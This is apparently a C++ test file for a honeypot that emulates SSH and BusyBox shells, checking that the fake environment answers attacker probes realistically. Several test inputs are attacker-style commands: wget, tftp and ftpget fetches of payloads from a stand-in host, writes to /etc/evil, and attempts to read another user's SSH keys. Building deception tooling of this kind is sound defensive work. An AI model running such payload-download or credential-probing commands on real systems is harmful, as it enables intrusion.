// Persona round 2: the second review's shell findings. Each test names
// the finding it pins, so a regression says which probe would catch it.
#include <arapuca/core/persona_state.hpp>
#include <arapuca/ssh/shell.hpp>
#include <arapuca/telnet/busybox.hpp>
#include <arapuca/telnet/device.hpp>

#include <gtest/gtest.h>

#include <algorithm>
#include <filesystem>
#include <fstream>
#include <memory>
#include <set>
#include <sstream>
#include <string>
#include <vector>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

const CommandRegistry& registry() {
    static const CommandRegistry kInstance = CommandRegistry::standard();
    return kInstance;
}

Shell make(const std::string& user = "root") {
    ShellContext ctx;
    ctx.username = user;
    ctx.cwd = user == "root" ? "/root" : "/home/" + user;
    ctx.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    ctx.client_address = "203.0.113.7";
    ctx.client_port = 40000;
    ctx.interactive = false;
    arapuca::ssh::assign_session_pids(ctx, 41122);
    return {registry(), std::move(ctx)};
}

bool contains(const std::string& text, const std::string& piece) {
    return text.find(piece) != std::string::npos;
}

// A1: the write gate reads mode, owner, group and the sticky bit, not
// an allowlist of directories. deploy owns /opt/app and writes there;
// a 444 file of its own refuses a write; another user's file in the
// sticky /tmp cannot be removed or renamed over.
TEST(PersonaRound2, WriteGateReadsModeOwnerAndSticky) {
    auto sh = make("deploy");
    auto result = sh.execute("echo hi > /opt/app/new.txt && cat /opt/app/new.txt");
    EXPECT_EQ("hi\n", result.output) << result.error;
    EXPECT_TRUE(contains(sh.execute("ls -l /opt/app/new.txt").output, "deploy deploy"));

    result = sh.execute("echo x > /tmp/ro.txt && chmod 444 /tmp/ro.txt && echo y > /tmp/ro.txt");
    EXPECT_TRUE(contains(result.error, "Permission denied")) << result.error;
    EXPECT_EQ("x\n", sh.execute("cat /tmp/ro.txt").output);
    // Removing it is the directory's business, and /tmp is writable.
    EXPECT_EQ(0, sh.execute("rm /tmp/ro.txt").status);
    EXPECT_EQ("", sh.execute("ls /tmp/ro.txt 2>/dev/null").output);

    // A file another user left in /tmp: sticky keeps it.
    auto root = make();
    (void)root.execute("echo secret > /tmp/rootfile");
    // The same tree, handed to deploy: root's file is not deploy's to take.
    ShellContext ctx = root.context();
    ctx.username = "deploy";
    ctx.cwd = "/home/deploy";
    Shell deploy{registry(), std::move(ctx)};
    result = deploy.execute("rm /tmp/rootfile");
    EXPECT_NE(0, result.status);
    EXPECT_TRUE(contains(result.error, "Operation not permitted")) << result.error;
    EXPECT_EQ("secret\n", deploy.execute("cat /tmp/rootfile").output);
    result = deploy.execute("echo mine > /tmp/mine && mv /tmp/mine /tmp/rootfile");
    EXPECT_NE(0, result.status);
    EXPECT_EQ("secret\n", deploy.execute("cat /tmp/rootfile").output);
    result = deploy.execute("echo z > /tmp/rootfile");
    EXPECT_TRUE(contains(result.error, "Permission denied")) << result.error;

    // Group write counts, and a directory without x keeps its files.
    result = deploy.execute("mkdir /tmp/grp && chmod 2775 /tmp/grp && echo a > /tmp/grp/f");
    EXPECT_EQ(0, result.status) << result.error;
    result = deploy.execute("cat /home/mdias/.ssh/authorized_keys");
    EXPECT_TRUE(contains(result.error, "Permission denied")) << result.error;
    result = deploy.execute("echo x > /etc/evil");
    EXPECT_TRUE(contains(result.error, "Permission denied")) << result.error;
    result = deploy.execute("echo x > /usr/bin/evil");
    EXPECT_TRUE(contains(result.error, "Permission denied")) << result.error;
    // Root still writes a 444 file, as root does.
    EXPECT_EQ(
        0, root.execute("echo a > /tmp/r444 && chmod 444 /tmp/r444 && echo b > /tmp/r444").status);
    EXPECT_EQ("b\n", root.execute("cat /tmp/r444").output);
}

}  // namespace

// -printf formats, -fprint writes through the write gate, and the time
// and regex predicates read the node instead of answering true.
TEST(PersonaRound2, FindPrintfFprintTimeAndRegex) {
    auto deploy = make("deploy");
    deploy.execute("mkdir -p /tmp/fd; echo hello > /tmp/fd/a.txt; echo x > /tmp/fd/b.log");
    auto result = deploy.execute("find /tmp/fd -name a.txt -printf '%p %f %s %m %u\\n'");
    EXPECT_EQ("/tmp/fd/a.txt a.txt 6 644 deploy\n", result.output);
    result = deploy.execute("find /tmp/fd -type f -printf '%f\\n' | sort");
    EXPECT_EQ("a.txt\nb.log\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -fprint /tmp/list.txt; cat /tmp/list.txt");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute(
        "find /tmp/fd -name a.txt -fprintf /tmp/list2.txt '%f:%s\\n'; "
        "cat /tmp/list2.txt");
    EXPECT_EQ("a.txt:6\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -fprint /etc/list.txt; echo $?");
    EXPECT_TRUE(contains(result.error, "Permission denied")) << result.error;
    EXPECT_TRUE(contains(result.output, "1\n")) << result.output;
    result = deploy.execute("find /tmp/fd -name a.txt -fls /tmp/fls.txt; cat /tmp/fls.txt");
    EXPECT_TRUE(contains(result.output, "/tmp/fd/a.txt")) << result.output;
    // A file made now is not a day old, and is under a minute old.
    result = deploy.execute("find /tmp/fd -name a.txt -mtime +0 -print; echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -mtime -1 -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -mmin -5 -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -mmin +5 -print; echo end");
    EXPECT_EQ("end\n", result.output);
    // An old staged file is old by every clock find asks about.
    result = deploy.execute("find /etc -maxdepth 1 -name passwd -mtime +30 -print");
    EXPECT_EQ("/etc/passwd\n", result.output);
    result = deploy.execute("find /etc -maxdepth 1 -name passwd -atime +30 -print");
    EXPECT_EQ("/etc/passwd\n", result.output);
    result = deploy.execute("find /etc -maxdepth 1 -name passwd -ctime +30 -print");
    EXPECT_EQ("/etc/passwd\n", result.output);
    // -newer compares against the reference file's mtime.
    result = deploy.execute("find /tmp/fd -name a.txt -newer /etc/passwd -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute(
        "find /etc -maxdepth 1 -name passwd -newer /tmp/fd/a.txt -print; "
        "echo end");
    EXPECT_EQ("end\n", result.output);
    // -regex matches the whole path, for real.
    result = deploy.execute("find /tmp/fd -regex '.*\\.txt' -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -regex '.*\\.zzz' -print; echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute("find /tmp/fd -iregex '.*A\\.TXT' -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
}

// The comma operator, -quit, -lname, -samefile, -inum, an unknown
// -user, a slash after a file, -size on a directory, -ls link counts
// and -exec printf with numeric conversions.
TEST(PersonaRound2, FindOperatorsAndEdges) {
    auto deploy = make("deploy");
    deploy.execute("mkdir -p /tmp/fd/sub; echo hello > /tmp/fd/a.txt; ln -s a.txt /tmp/fd/link");
    auto result = deploy.execute("find /tmp/fd -name a.txt -print , -name b.log -print; echo end");
    EXPECT_EQ("/tmp/fd/a.txt\nend\n", result.output);
    result = deploy.execute("find /tmp/fd -type f -print -quit | wc -l");
    EXPECT_EQ("1\n", result.output);
    result = deploy.execute("find /tmp/fd -lname 'a.*' -print");
    EXPECT_EQ("/tmp/fd/link\n", result.output);
    result = deploy.execute("find /tmp/fd -samefile /tmp/fd/a.txt -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("stat -c %i /tmp/fd/a.txt");
    const std::string inode = result.output.substr(0, result.output.find('\n'));
    result = deploy.execute("find /tmp/fd -inum " + inode + " -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -user nosuchuser99 -print; echo $?");
    EXPECT_TRUE(contains(result.error, "not the name of a known user")) << result.error;
    EXPECT_TRUE(contains(result.output, "1\n")) << result.output;
    result = deploy.execute("find /etc/passwd/ -print; echo $?");
    EXPECT_TRUE(contains(result.error, "Not a directory")) << result.error;
    EXPECT_TRUE(contains(result.output, "1\n")) << result.output;
    // A directory's size is its 4096 entry, not "matches everything".
    result = deploy.execute("find /tmp -maxdepth 1 -name fd -size +100k -print; echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute("find /tmp -maxdepth 1 -name fd -size -100k -print");
    EXPECT_EQ("/tmp/fd\n", result.output);
    // -ls shows a directory's real link count (2 + subdirectories).
    result = deploy.execute("find /tmp -maxdepth 1 -name fd -ls");
    EXPECT_TRUE(contains(result.output, " 3 deploy")) << result.output;
    result = deploy.execute("find /tmp/fd -name a.txt -exec printf '%d %s\\n' 42 {} \\;");
    EXPECT_EQ("42 /tmp/fd/a.txt\n", result.output);
    // -newermt takes a date.
    result = deploy.execute("find /tmp/fd -name a.txt -newermt '2020-01-01' -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -newermt '2999-01-01' -print; echo end");
    EXPECT_EQ("end\n", result.output);
}

// -exec runs the program on its operands, not on the found path:
// ls, cat, test and grep read what they were given.
TEST(PersonaRound2, FindExecUsesOperands) {
    auto deploy = make("deploy");
    deploy.execute("mkdir -p /tmp/fd; echo hello > /tmp/fd/a.txt");
    auto result = deploy.execute("find /tmp/fd -name a.txt -exec ls /etc/hostname \\;");
    EXPECT_EQ("/etc/hostname\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec cat /etc/hostname \\;");
    EXPECT_EQ("srv-web-03\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec test -f /etc/hostname \\; -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute(
        "find /tmp/fd -name a.txt -exec test -d /etc/hostname \\; -print; "
        "echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute(
        "find /tmp/fd -name a.txt -exec test -w /etc/passwd \\; -print; "
        "echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec test -r /etc/passwd \\; -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec test x = x \\; -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec test x = y \\; -print; echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec test 3 -gt 2 \\; -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec test -n '' \\; -print; echo end");
    EXPECT_EQ("end\n", result.output);
    // grep -q prints nothing, in -exec or typed; the status speaks.
    result = deploy.execute("find /tmp/fd -name a.txt -exec grep -q hello {} \\; -print");
    EXPECT_EQ("/tmp/fd/a.txt\n", result.output);
    result = deploy.execute("grep -q hello /tmp/fd/a.txt; echo $?");
    EXPECT_EQ("0\n", result.output);
    result = deploy.execute("grep -q zzz /tmp/fd/a.txt; echo $?");
    EXPECT_EQ("1\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec grep -q zzz {} \\; -print; echo end");
    EXPECT_EQ("end\n", result.output);
    // grep's operand is its file, not the found path.
    result = deploy.execute("find /tmp/fd -name a.txt -exec grep srv /etc/hostname \\;");
    EXPECT_EQ("srv-web-03\n", result.output);
}

// Programs a probe runs through -exec answer instead of succeeding
// silently: python3 and perl print, kill checks, sudo refuses
// without a terminal, env carries the download capture through.
TEST(PersonaRound2, FindExecProgramsAnswer) {
    auto deploy = make("deploy");
    auto result = deploy.execute("find /tmp -maxdepth 0 -exec python3 -c 'print(41+1)' \\;");
    EXPECT_EQ("42\n", result.output) << result.error;
    result = deploy.execute("python3 -c 'print(\"hi\")'");
    EXPECT_EQ("hi\n", result.output) << result.error;
    result = deploy.execute("find /tmp -maxdepth 0 -exec perl -e 'print 7' \\;");
    EXPECT_EQ("7", result.output) << result.error;
    result = deploy.execute(R"(perl -e 'print "x\n"')");
    EXPECT_EQ("x\n", result.output) << result.error;
    result = deploy.execute("find /tmp -maxdepth 0 -exec kill -0 1 \\; -print");
    EXPECT_EQ("/tmp\n", result.output);
    result = deploy.execute("find /tmp -maxdepth 0 -exec kill -0 999999 \\; -print; echo end");
    EXPECT_EQ("end\n", result.output);
    EXPECT_TRUE(contains(result.error, "No such process")) << result.error;
    result = deploy.execute("find /tmp -maxdepth 0 -exec sudo id \\; -print; echo end");
    EXPECT_EQ("end\n", result.output);
    EXPECT_TRUE(contains(result.error, "sudo:")) << result.error;
    result = deploy.execute("find /tmp -maxdepth 0 -exec sleep 0 \\; -print");
    EXPECT_EQ("/tmp\n", result.output);
    result = deploy.execute("find /tmp -maxdepth 0 -exec env FOO=bar wget -q http://1.2.3.4/x \\;");
    ASSERT_EQ(1U, result.urls.size()) << result.error;
    EXPECT_EQ("http://1.2.3.4/x", result.urls[0]);
    result = deploy.execute("env FOO=bar wget -q http://1.2.3.4/y");
    ASSERT_EQ(1U, result.urls.size()) << result.error;
    EXPECT_EQ("http://1.2.3.4/y", result.urls[0]);
}

// timeout, nice, stdbuf and setsid exist and wrap; type and which
// agree on ip.
TEST(PersonaRound2, WrappersExistAndTypeAgrees) {
    auto deploy = make("deploy");
    EXPECT_EQ("/usr/bin/timeout\n", deploy.execute("which timeout").output);
    EXPECT_EQ("/usr/bin/nice\n", deploy.execute("which nice").output);
    EXPECT_EQ("/usr/bin/stdbuf\n", deploy.execute("which stdbuf").output);
    EXPECT_EQ("/usr/bin/setsid\n", deploy.execute("which setsid").output);
    EXPECT_EQ("hi\n", deploy.execute("timeout 5 echo hi").output);
    EXPECT_EQ("hi\n", deploy.execute("nice echo hi").output);
    EXPECT_EQ("hi\n", deploy.execute("stdbuf -oL echo hi").output);
    EXPECT_EQ("hi\n", deploy.execute("setsid echo hi").output);
    EXPECT_EQ("hi\n", deploy.execute("find /tmp -maxdepth 0 -exec timeout 5 echo hi \\;").output);
    EXPECT_EQ("ip is /usr/sbin/ip\n", deploy.execute("type ip").output);
    EXPECT_EQ("/usr/sbin/ip\n", deploy.execute("which ip").output);
    EXPECT_TRUE(contains(deploy.execute("ls -l /usr/bin/timeout").output, "timeout"));
}

// -exec sh -c is the real shell in a child context: assignments,
// loops, conditionals, arithmetic, tilde and glob work, $PPID is
// the session shell, and unexported variables do not leak in.
TEST(PersonaRound2, FindExecShellIsReal) {
    auto deploy = make("deploy");
    deploy.execute("mkdir -p /tmp/fd; echo x > /tmp/fd/a.txt; echo y > /tmp/fd/b.txt");
    EXPECT_EQ("5\n", deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'x=5; echo $x' \\;").output);
    EXPECT_EQ("a\nb\n",
              deploy
                  .execute("find /tmp -maxdepth 0 -exec sh -c 'for i in a b; do echo $i; done' "
                           "\\;")
                  .output);
    EXPECT_EQ("yes\n",
              deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'if true; then echo yes; fi' \\;")
                  .output);
    EXPECT_EQ("5\n",
              deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'echo $((2+3))' \\;").output);
    EXPECT_EQ("/home/deploy\n",
              deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'echo ~' \\;").output);
    EXPECT_EQ("/tmp/fd/a.txt /tmp/fd/b.txt\n",
              deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'echo /tmp/fd/*.txt' \\;").output);
    const std::string shell_pid = deploy.execute("echo $$").output;
    auto result = deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'echo $PPID' \\;");
    EXPECT_EQ(shell_pid, result.output);
    result = deploy.execute("sh -c 'echo $PPID'");
    EXPECT_EQ(shell_pid, result.output);
    deploy.execute("SECRET=hidden");
    result = deploy.execute(R"(find /tmp -maxdepth 0 -exec sh -c 'echo "[$SECRET]"' \;)");
    EXPECT_EQ("[]\n", result.output);
    deploy.execute("export SHOWN=visible");
    result = deploy.execute(R"(find /tmp -maxdepth 0 -exec sh -c 'echo "[$SHOWN]"' \;)");
    EXPECT_EQ("[visible]\n", result.output);
    result = deploy.execute("find /tmp/fd -name a.txt -exec sh -c 'echo $0 $1' name {} \\;");
    EXPECT_EQ("name /tmp/fd/a.txt\n", result.output);
    // The child's cd and variables stay in the child.
    deploy.execute("cd /tmp");
    result = deploy.execute("find /tmp -maxdepth 0 -exec sh -c 'cd /etc; echo $PWD' \\; ; pwd");
    EXPECT_EQ("/etc\n/tmp\n", result.output);
}

// printenv and env read their arguments over SSH too.
TEST(PersonaRound2, PrintenvAndEnvReadArgv) {
    auto deploy = make("deploy");
    EXPECT_EQ("/home/deploy\n", deploy.execute("printenv HOME").output);
    auto result = deploy.execute("printenv NO_SUCH_VAR_99; echo $?");
    EXPECT_EQ("1\n", result.output);
    result = deploy.execute("printenv HOME USER");
    EXPECT_EQ("/home/deploy\ndeploy\n", result.output);
    EXPECT_EQ("bar\n", deploy.execute("env FOO=bar printenv FOO").output);
    result = deploy.execute("env -i printenv; echo end");
    EXPECT_EQ("end\n", result.output);
    result = deploy.execute("env -u HOME printenv HOME; echo $?");
    EXPECT_EQ("1\n", result.output);
    result = deploy.execute("env FOO=bar");
    EXPECT_TRUE(contains(result.output, "FOO=bar\n")) << result.output;
    EXPECT_TRUE(contains(result.output, "HOME=/home/deploy\n")) << result.output;
    result = deploy.execute("env nosuchcmd99; echo $?");
    EXPECT_EQ("127\n", result.output);
    EXPECT_TRUE(contains(result.error, "nosuchcmd99")) << result.error;
}

// /proc names the session: its sshd, its shell and the command now
// running; /proc/self is a link to that command, and /proc/1/exe
// resolves. ps shows the shell's real parent, not 1.
TEST(PersonaRound2, ProcNamesTheSession) {
    auto deploy = make("deploy");
    const std::string shell_pid = deploy.execute("echo $$").output;
    const std::string ppid = deploy.execute("echo $PPID").output;
    EXPECT_NE("1\n", ppid);
    auto result =
        deploy.execute("cat /proc/" + shell_pid.substr(0, shell_pid.size() - 1) + "/comm");
    EXPECT_EQ("bash\n", result.output) << result.error;
    result = deploy.execute("cat /proc/" + ppid.substr(0, ppid.size() - 1) + "/comm");
    EXPECT_EQ("sshd\n", result.output) << result.error;
    result = deploy.execute("readlink /proc/1/exe");
    EXPECT_EQ("/sbin/init\n", result.output) << result.error;
    result = deploy.execute("ls -l /proc/self");
    EXPECT_TRUE(contains(result.output, "/proc/self -> ")) << result.output;
    result = deploy.execute("readlink /proc/self/exe");
    EXPECT_EQ("/usr/bin/readlink\n", result.output) << result.error;
    result = deploy.execute("cat /proc/self/comm");
    EXPECT_EQ("cat\n", result.output);
    // The current command has its own /proc entry while it runs.
    result = deploy.execute("ls /proc/self/fd");
    EXPECT_TRUE(contains(result.output, "0")) << result.output;
    result = deploy.execute("ps -o pid,ppid,comm | grep bash");
    EXPECT_TRUE(contains(result.output, ppid.substr(0, ppid.size() - 1))) << result.output;
    // A child shell is a new pid whose parent is the session shell.
    result = deploy.execute("sh -c 'echo $$ $PPID'");
    EXPECT_TRUE(contains(result.output, " " + shell_pid)) << result.output;
    EXPECT_NE(shell_pid, result.output.substr(0, result.output.find(' ')) + "\n");
    result = deploy.execute("bash -c 'echo $BASHPID $PPID'");
    EXPECT_TRUE(contains(result.output, " " + shell_pid)) << result.output;
}

// /dev/stdin, stdout, stderr and fd work; /dev/pts/0 exists;
// /var/run points at /run and the sockets ss names are there.
TEST(PersonaRound2, DevAndRunExist) {
    auto deploy = make("deploy");
    EXPECT_EQ("hi\n", deploy.execute("echo hi | cat /dev/stdin").output);
    EXPECT_EQ("hi\n", deploy.execute("echo hi > /dev/stdout").output);
    auto result = deploy.execute("echo hi > /dev/stderr");
    EXPECT_EQ("hi\n", result.error);
    EXPECT_EQ("hi\n", deploy.execute("echo hi | cat /dev/fd/0").output);
    result = deploy.execute("wget -qO /dev/stdout http://1.2.3.4/x");
    EXPECT_FALSE(result.output.empty()) << result.error;
    ASSERT_EQ(1U, result.urls.size());
    result = deploy.execute("ls -l /dev/pts/0");
    EXPECT_TRUE(contains(result.output, "crw--w----")) << result.output;
    EXPECT_TRUE(contains(result.output, "deploy tty")) << result.output;
    result = deploy.execute("readlink /var/run");
    EXPECT_EQ("../run\n", result.output) << result.error;
    result = deploy.execute(
        "ls -l /run/dbus/system_bus_socket /run/systemd/notify "
        "/var/run/postgresql/.s.PGSQL.5432");
    EXPECT_TRUE(contains(result.output, "srw")) << result.output;
    EXPECT_EQ("", result.error) << result.error;
    result = deploy.execute("test -S /run/dbus/system_bus_socket && echo sock");
    EXPECT_EQ("sock\n", result.output);
}

// An IPv6 client is in the socket table, netstat and /proc/net/tcp6.
TEST(PersonaRound2, Ipv6ClientInSocketTable) {
    ShellContext ctx;
    ctx.username = "deploy";
    ctx.cwd = "/home/deploy";
    ctx.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    ctx.client_address = "2001:db8::7";
    ctx.client_port = 40000;
    ctx.interactive = false;
    arapuca::ssh::assign_session_pids(ctx, 41122);
    Shell sh(registry(), std::move(ctx));
    auto result = sh.execute("ss -tn | grep ESTAB");
    EXPECT_TRUE(contains(result.output, "[2001:db8::7]:40000")) << result.output;
    result = sh.execute("netstat -tn | grep ESTABLISHED");
    EXPECT_TRUE(contains(result.output, "2001:db8::7:40000")) << result.output;
    result = sh.execute("cat /proc/net/tcp6");
    EXPECT_TRUE(contains(result.output, "01")) << result.output;
    EXPECT_GT(result.output.size(), 200U) << result.output;
}

// /dev nodes carry distinct major:minor, stat %t%T agrees, zero and
// urandom generate capped bytes, and dd takes bs suffixes.
TEST(PersonaRound2, DevNumbersAndBytes) {
    auto deploy = make("deploy");
    auto result = deploy.execute("ls -l /dev/null /dev/zero /dev/full /dev/random /dev/urandom");
    EXPECT_TRUE(contains(result.output, "1, 3")) << result.output;
    EXPECT_TRUE(contains(result.output, "1, 5")) << result.output;
    EXPECT_TRUE(contains(result.output, "1, 7")) << result.output;
    EXPECT_TRUE(contains(result.output, "1, 8")) << result.output;
    EXPECT_TRUE(contains(result.output, "1, 9")) << result.output;
    EXPECT_EQ("13\n", deploy.execute("stat -c '%t%T' /dev/null").output);
    EXPECT_EQ("15\n", deploy.execute("stat -c '%t%T' /dev/zero").output);
    result = deploy.execute("head -c 16 /dev/zero | wc -c");
    EXPECT_EQ("16\n", result.output);
    result = deploy.execute("head -c 16 /dev/urandom | wc -c");
    EXPECT_EQ("16\n", result.output);
    result = deploy.execute("dd if=/dev/zero of=/tmp/z bs=1k count=2 2>/dev/null; wc -c < /tmp/z");
    EXPECT_EQ("2048\n", result.output) << result.error;
    result =
        deploy.execute("dd if=/dev/urandom of=/tmp/r bs=512 count=1 2>/dev/null; wc -c < /tmp/r");
    EXPECT_EQ("512\n", result.output) << result.error;
}

// wget/curl --help answers help and captures nothing; -P, -o and -i
// do what they say; curl -w, -r and -I answer for real, and -I
// captures no body.
TEST(PersonaRound2, DownloadsHelpAndOptions) {
    auto deploy = make("deploy");
    auto result = deploy.execute("wget --help");
    EXPECT_TRUE(contains(result.output, "Usage: wget")) << result.output << result.error;
    EXPECT_TRUE(result.urls.empty());
    result = deploy.execute("wget -h");
    EXPECT_TRUE(contains(result.output, "Usage: wget")) << result.output << result.error;
    EXPECT_TRUE(result.urls.empty());
    result = deploy.execute("curl --help");
    EXPECT_TRUE(contains(result.output, "Usage: curl")) << result.output << result.error;
    EXPECT_TRUE(result.urls.empty());
    result = deploy.execute("curl -h");
    EXPECT_TRUE(contains(result.output, "Usage: curl")) << result.output << result.error;
    EXPECT_TRUE(result.urls.empty());

    deploy.execute("mkdir -p /tmp/dl");
    result = deploy.execute("wget -q -P /tmp/dl http://1.2.3.4/a.sh");
    ASSERT_EQ(1U, result.urls.size());
    EXPECT_TRUE(contains(deploy.execute("ls /tmp/dl").output, "a.sh"));
    result = deploy.execute("wget -o /tmp/w.log http://1.2.3.4/b.sh");
    ASSERT_EQ(1U, result.urls.size());
    EXPECT_EQ("", result.error) << result.error;
    EXPECT_TRUE(contains(deploy.execute("cat /tmp/w.log").output, "Saving to:"));

    deploy.execute("printf 'http://1.2.3.4/one.sh\\nhttp://1.2.3.4/two.sh\\n' > /tmp/urls.txt");
    result = deploy.execute("wget -q -i /tmp/urls.txt");
    ASSERT_EQ(2U, result.urls.size()) << result.error;
    const std::string home = deploy.execute("ls").output;
    EXPECT_TRUE(contains(home, "one.sh")) << home;
    EXPECT_TRUE(contains(home, "two.sh")) << home;

    result = deploy.execute(
        "curl -s -o /dev/null -w '%{http_code} %{size_download} %{content_type} "
        "%{url_effective}\\n' http://1.2.3.4/x.json");
    EXPECT_TRUE(result.output.starts_with("200 ")) << result.output;
    EXPECT_TRUE(contains(result.output, "application/json")) << result.output;
    EXPECT_TRUE(contains(result.output, "http://1.2.3.4/x.json")) << result.output;
    EXPECT_FALSE(contains(result.output, "%{")) << result.output;

    EXPECT_EQ("10\n", deploy.execute("curl -s -r 0-9 http://1.2.3.4/x.txt | wc -c").output);
    EXPECT_EQ("10\n", deploy.execute("curl -s -r -10 http://1.2.3.4/x.txt | wc -c").output);

    result = deploy.execute("curl -I http://1.2.3.4/x.json");
    EXPECT_TRUE(contains(result.output, "HTTP/1.1 200 OK")) << result.output;
    EXPECT_TRUE(contains(result.output, "Server:")) << result.output;
    EXPECT_TRUE(contains(result.output, "Date:")) << result.output;
    EXPECT_TRUE(contains(result.output, "Content-Type: application/json")) << result.output;
    EXPECT_TRUE(contains(result.output, "Content-Length:")) << result.output;
    EXPECT_TRUE(contains(result.output, "ETag:")) << result.output;
    EXPECT_TRUE(result.urls.empty()) << "HEAD must not capture a body";
}

// The staged body reads as its extension, not ELF for everything.
// Every download body by extension, kept in one test.
// NOLINTNEXTLINE(readability-function-cognitive-complexity)
TEST(PersonaRound2, DownloadBodyByExtension) {
    auto deploy = make("deploy");
    const auto body = [&deploy](const std::string& name) {
        auto result = deploy.execute("wget -qO- http://1.2.3.4/" + name);
        EXPECT_EQ(1U, result.urls.size()) << name;
        return result.output;
    };
    EXPECT_TRUE(body("f.json").starts_with("{"));
    EXPECT_TRUE(body("f.xml").starts_with("<?xml"));
    EXPECT_TRUE(body("f.svg").starts_with("<svg") || contains(body("f.svg"), "<svg"));
    EXPECT_FALSE(
        body("f.js").starts_with("\x7f"
                                 "ELF"));
    EXPECT_TRUE(contains(body("f.js"), "function") || contains(body("f.js"), "var "));
    EXPECT_FALSE(
        body("f.css").starts_with("\x7f"
                                  "ELF"));
    EXPECT_TRUE(contains(body("f.css"), "{"));
    EXPECT_TRUE(
        body("f.png").starts_with("\x89"
                                  "PNG"));
    EXPECT_TRUE(body("f.jpg").starts_with("\xff\xd8\xff"));
    EXPECT_TRUE(body("f.gif").starts_with("GIF8"));
    EXPECT_TRUE(body("f.pdf").starts_with("%PDF"));
    EXPECT_TRUE(body("f.zip").starts_with("PK\x03\x04"));
    EXPECT_TRUE(body("f.gz").starts_with("\x1f\x8b"));
    EXPECT_TRUE(body("f.bz2").starts_with("BZh"));
    EXPECT_TRUE(
        body("f.xz").starts_with("\xfd"
                                 "7zXZ"));
    const std::string tar = body("f.tar");
    ASSERT_GT(tar.size(), 265U);
    EXPECT_EQ("ustar", tar.substr(257, 5));
    EXPECT_TRUE(contains(body("f.csv"), ","));
    EXPECT_TRUE(
        body("f.bin").starts_with("\x7f"
                                  "ELF"));

    auto result = deploy.execute("wget http://999.999.999.999/x.sh");
    EXPECT_NE(0, result.status);
    EXPECT_FALSE(contains(result.error, "Permission denied")) << result.error;
    EXPECT_TRUE(contains(result.error, "unable to resolve") || contains(result.error, "Invalid") ||
                contains(result.error, "invalid"))
        << result.error;
}

// The camera: /dev/null is a sink, curl is an ARM build, tftp and
// ftpget leave a body, and a bad address is not permission denied.
TEST(PersonaRound2, CameraDownloads) {
    ShellContext ctx;
    ctx.persona = arapuca::ssh::Persona::Busybox;
    ctx.cwd = "/";
    ctx.hostname = "LocalHost";
    ctx.local_port = 23;
    ctx.client_address = "203.0.113.7";
    ctx.client_port = 40000;
    ctx.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
    arapuca::telnet::start_device_session(ctx);
    static const CommandRegistry kCamera = arapuca::telnet::busybox_registry();
    Shell camera(kCamera, std::move(ctx));

    auto result = camera.execute("wget -O /dev/null http://1.2.3.4/x.sh");
    ASSERT_EQ(1U, result.urls.size()) << result.error;
    EXPECT_EQ("0\n", camera.execute("wc -c < /dev/null").output);
    EXPECT_EQ("", camera.execute("cat /dev/null").output);

    result = camera.execute("curl --version");
    EXPECT_FALSE(contains(result.output, "x86_64")) << result.output;
    EXPECT_FALSE(contains(result.output, "Ubuntu")) << result.output;
    EXPECT_TRUE(contains(result.output, "arm")) << result.output;

    result = camera.execute("tftp -g -r payload 1.2.3.4");
    ASSERT_EQ(1U, result.urls.size()) << result.error;
    EXPECT_NE("0\n", camera.execute("wc -c < /payload").output);
    result = camera.execute("ftpget 1.2.3.4 payload2");
    ASSERT_EQ(1U, result.urls.size()) << result.error;
    EXPECT_NE("0\n", camera.execute("wc -c < /payload2").output);

    result = camera.execute("wget http://999.999.999.999/x.sh");
    EXPECT_NE(0, result.status);
    EXPECT_FALSE(contains(result.error, "Permission denied")) << result.error;
    EXPECT_TRUE(contains(result.error + result.output, "bad address"))
        << result.error << result.output;
}

// ss summary, filters and detail flags; netstat extended columns;
// lsof selectors and column meanings.
TEST(PersonaRound2, SocketToolsDetail) {
    auto deploy = make("deploy");
    std::string out = deploy.execute("ss -s").output;
    EXPECT_TRUE(contains(out, "Total:")) << out;
